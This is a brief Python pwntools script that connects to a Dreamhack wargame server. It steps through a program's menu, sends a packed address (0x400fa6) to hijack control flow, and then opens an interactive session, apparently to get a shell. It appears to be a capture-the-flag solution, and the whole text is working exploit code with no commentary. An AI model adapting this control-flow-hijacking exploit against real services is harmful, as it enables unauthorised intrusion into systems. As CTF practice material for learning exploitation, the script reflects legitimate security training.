from pwn import *

p = remote("host3.dreamhack.games", 8710)

p.sendlineafter(": ", "1")
p.sendlineafter(": ", "2")
p.sendlineafter(": ", "3")
p.sendlineafter(": ", p64(0x400fa6))
p.sendlineafter(": ", "4")
p.sendlineafter(": ", "3")

p.interactive()